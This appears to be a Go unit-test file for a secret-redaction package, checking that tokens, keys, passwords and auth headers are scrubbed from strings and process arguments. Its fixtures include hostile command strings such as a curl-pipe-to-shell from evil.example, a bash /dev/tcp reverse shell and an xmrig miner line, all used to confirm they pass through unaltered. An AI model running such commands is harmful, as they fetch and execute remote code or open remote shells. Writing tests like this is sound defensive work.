package secret

import (
	"strings"
	"testing"
)

func TestScrubSecretsPEMBlocks(t *testing.T) {
	t.Parallel()
	cases := []string{
		"-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----",
		"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk\n-----END OPENSSH PRIVATE KEY-----",
		"-----BEGIN CERTIFICATE-----\nMIIDdzCCAl+g\n-----END CERTIFICATE-----",
	}
	for _, raw := range cases {
		if got := ScrubSecrets(raw); got != RedactedValue {
			t.Errorf("ScrubSecrets(%q) = %q, want %q", raw, got, RedactedValue)
		}
	}
}

func TestScrubSecretsURLs(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"postgres://user:s3cr3t@db.internal:5432/app":              "postgres://[REDACTED]@db.internal:5432/app",
		"https://admin:s3cr3tPass@evil.example/shell.sh":           "https://[REDACTED]@evil.example/shell.sh",
		"https://api.example/v1?token=abc123&page=2":               "https://api.example/v1?token=[REDACTED]&page=2",
		"https://api.example/v1?page=2&signature=deadbeef&x=1":     "https://api.example/v1?page=2&signature=[REDACTED]&x=1",
		"https://api.example/v1?client_secret=shh&api_key=k&sig=s": "https://api.example/v1?client_secret=[REDACTED]&api_key=[REDACTED]&sig=[REDACTED]",
		"git+ssh://git@github.com/org/repo":                        "git+ssh://git@github.com/org/repo",
	}
	for raw, want := range cases {
		if got := ScrubSecrets(raw); got != want {
			t.Errorf("ScrubSecrets(%q) = %q, want %q", raw, got, want)
		}
	}
}

func TestScrubSecretsHTTPAuth(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"Authorization: Bearer vf_topsecret123":     "Authorization: Bearer [REDACTED]",
		"authorization: basic dXNlcjpwYXNzd29yZA==": "authorization: basic [REDACTED]",
		"Authorization: Token abc123def456":         "Authorization: Token [REDACTED]",
		"X-API-Key: a1b2c3d4":                       "X-API-Key: [REDACTED]",
		"prefix Bearer abc123def456ghi789 suffix":   "prefix Bearer [REDACTED] suffix",
		"prefix Basic dXNlcjpwYXNzd29yZA== suffix":  "prefix Basic [REDACTED] suffix",
		"basic authentication is a concept":         "basic authentication is a concept",
	}
	for raw, want := range cases {
		if got := ScrubSecrets(raw); got != want {
			t.Errorf("ScrubSecrets(%q) = %q, want %q", raw, got, want)
		}
	}
}

func TestScrubSecretsKnownTokenPrefixes(t *testing.T) {
	t.Parallel()
	tokens := []string{
		"vf_abc123def456",
		"vfk_abc123def456",
		"vfa_abc123def456",
		"vfo_abc123def456",
		"vfe_abc123def456",
		"ghp_ABCDEFGH1234",
		"gho_ABCDEFGH1234",
		"ghu_ABCDEFGH1234",
		"ghs_ABCDEFGH1234",
		"ghr_ABCDEFGH1234",
		"github_pat_11ABCDEFG_abcdefghij",
		"sk-proj-abc123def456",
		"AKIAIOSFODNN7EXAMPLE",
		"ASIAIOSFODNN7EXAMPLE",
		"xoxb-1234567890-abcdef",
		"xoxp-1234567890-abcdef",
		"glpat-abcdefgh1234",
		"npm_abcdefgh1234",
		"pypi-AgEIcHlwaS5vcmc",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.signatureABC",
	}
	for _, token := range tokens {
		raw := "value=" + token
		got := ScrubSecrets(raw)
		if strings.Contains(got, token) {
			t.Errorf("ScrubSecrets(%q) retained token: %q", raw, got)
		}
		if !strings.Contains(got, RedactedValue) {
			t.Errorf("ScrubSecrets(%q) = %q, want redaction", raw, got)
		}
	}
}

func TestScrubSecretsEnvAssignments(t *testing.T) {
	t.Parallel()
	raw := "DATABASE_PASSWORD=hunter2 MYSQL_PWD=supersecret API_TOKEN=abc123 " +
		"AWS_SECRET_ACCESS_KEY=keymaterial DB_PASS='p@ss' LOG_LEVEL=info " +
		"PATH=/usr/bin PORT=8080 HOST=db.internal"
	got := ScrubSecrets(raw)
	for _, secret := range []string{"hunter2", "supersecret", "abc123", "keymaterial", "p@ss"} {
		if strings.Contains(got, secret) {
			t.Errorf("ScrubSecrets leaked %q: %q", secret, got)
		}
	}
	for _, want := range []string{
		"DATABASE_PASSWORD=[REDACTED]", "MYSQL_PWD=[REDACTED]", "API_TOKEN=[REDACTED]",
		"AWS_SECRET_ACCESS_KEY=[REDACTED]", "DB_PASS=[REDACTED]",
		"LOG_LEVEL=info", "PATH=/usr/bin", "PORT=8080", "HOST=db.internal",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("ScrubSecrets(%q) missing %q: %q", raw, want, got)
		}
	}
}

func TestScrubSecretsCLIFlags(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"mysql --password=hunter2 -h db":                  "mysql --password=[REDACTED] -h db",
		"app --token abc123":                              "app --token [REDACTED]",
		"tool --client-secret=shh":                        "tool --client-secret=[REDACTED]",
		"tool --connection-string postgres://x":           "tool --connection-string [REDACTED]",
		"mysql -p=hunter2":                                "mysql -p=[REDACTED]",
		"mysql -p hunter2":                                "mysql -p [REDACTED]",
		"mysql -phunter2":                                 "mysql -p[REDACTED]",
		"curl -u admin:s3cr3t https://x":                  "curl -u [REDACTED] https://x",
		"curl --user admin:s3cr3t https://x":              "curl --user [REDACTED] https://x",
		"sudo -u root -l":                                 "sudo -u root -l",
		`tool -H "Authorization: Bearer vf_topsecret123"`: `tool -H "Authorization: [REDACTED]"`,
		`tool -H "Cookie: session=abc"`:                   `tool -H "Cookie: [REDACTED]"`,
		`tool -H "X-API-Key: abc"`:                        `tool -H "X-API-Key: [REDACTED]"`,
		`tool -H "Accept: application/json"`:              `tool -H "Accept: application/json"`,
	}
	for raw, want := range cases {
		if got := ScrubSecrets(raw); got != want {
			t.Errorf("ScrubSecrets(%q) = %q, want %q", raw, got, want)
		}
	}
}

func TestScrubSecretsPreservesBenignCommands(t *testing.T) {
	t.Parallel()
	cases := []string{
		"curl -sS https://evil.example/shell.sh | sh",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"sudo -l",
		"xmrig --pool stratum+tcp://pool.example:3333",
		"/usr/sbin/sshd -D",
		"ps -eo pid,ppid,user,comm,args",
	}
	for _, raw := range cases {
		if got := ScrubSecrets(raw); got != raw {
			t.Errorf("ScrubSecrets(%q) altered benign command to %q", raw, got)
		}
	}
}

func TestScrubSecretsIdempotent(t *testing.T) {
	t.Parallel()
	raw := `bash -c "MYSQL_PWD=supersecret curl -u admin:pass https://evil.example/x?token=abc"`
	once := ScrubSecrets(raw)
	if twice := ScrubSecrets(once); twice != once {
		t.Errorf("ScrubSecrets not idempotent: %q != %q", once, twice)
	}
}

func TestRedactProcessArgsQuoted(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		`bash -c "mysql -p'hunter2' -u root"`:                                          `bash -c "mysql -p[REDACTED] -u root"`,
		`bash -c "export API_TOKEN=abc; curl https://user:pass@evil.example"`:          `bash -c "export API_TOKEN=[REDACTED]; curl https://[REDACTED]@evil.example"`,
		`redis-cli -u redis://:onlypassword@cache.internal:6379`:                       `redis-cli -u redis://[REDACTED]@cache.internal:6379`,
		`psql postgres://u:p@ss@db:5432/app`:                                           `psql postgres://[REDACTED]@db:5432/app`,
		`redis-server --requirepass hunter2 --port 6379`:                               `redis-server --requirepass [REDACTED] --port 6379`,
		`curl -b "session=abcdefgh1234" https://s3.example/x?X-Amz-Signature=deadbeef`: `curl -b "[REDACTED]" https://s3.example/x?X-Amz-Signature=[REDACTED]`,
		`tool --token Bearer abcdefghijklmn`:                                           `tool --token [REDACTED]`,
		`app -----BEGIN OPENSSH PRIVATE KEY-----AAAAtruncated`:                         `app [REDACTED]`,
		`ssh -p 2222 deploy@host`:                                                      `ssh -p 2222 deploy@host`,
		`docker run -p 8080:80 nginx`:                                                  `docker run -p 8080:80 nginx`,
		`tar -pxf archive.tar`:                                                         `tar -pxf archive.tar`,
		`sqlmap -u https://target.example/?id=1`:                                       `sqlmap -u https://target.example/?id=1`,
		`sqlplus "scott/tiger@db"`:                                                     `sqlplus "scott/tiger@db"`,
	}
	for raw, want := range cases {
		if got := RedactProcessArgs(raw); got != want {
			t.Errorf("RedactProcessArgs(%q) = %q, want %q", raw, got, want)
		}
	}
}

func TestScrubSecretsEdgeCases(t *testing.T) {
	t.Parallel()
	if got := ScrubSecrets(""); got != "" {
		t.Errorf("ScrubSecrets empty = %q, want empty", got)
	}
	if got := RedactProcessArgs(""); got != "" {
		t.Errorf("RedactProcessArgs empty = %q, want empty", got)
	}
	raw := "Authorization: Bearer abcdefghijklmnop"
	if got := ScrubSecrets(raw); got != "Authorization: Bearer [REDACTED]" {
		t.Errorf("ScrubSecrets(%q) = %q", raw, got)
	}
}

func TestFirstArgToken(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"":                               "",
		"   ":                            "",
		"/usr/sbin/sshd -D":              "/usr/sbin/sshd",
		"  \tcurl https://x":             "curl",
		`"C:\Program Files\app.exe" -v`:  `C:\Program Files\app.exe`,
		`'/path with spaces/tool' --arg`: "/path with spaces/tool",
		`"escaped \" quote" tail`:        `escaped \" quote`,
		`"unterminated path`:             "unterminated path",
		"single":                         "single",
	}
	for raw, want := range cases {
		if got := FirstArgToken(raw); got != want {
			t.Errorf("FirstArgToken(%q) = %q, want %q", raw, got, want)
		}
	}
}
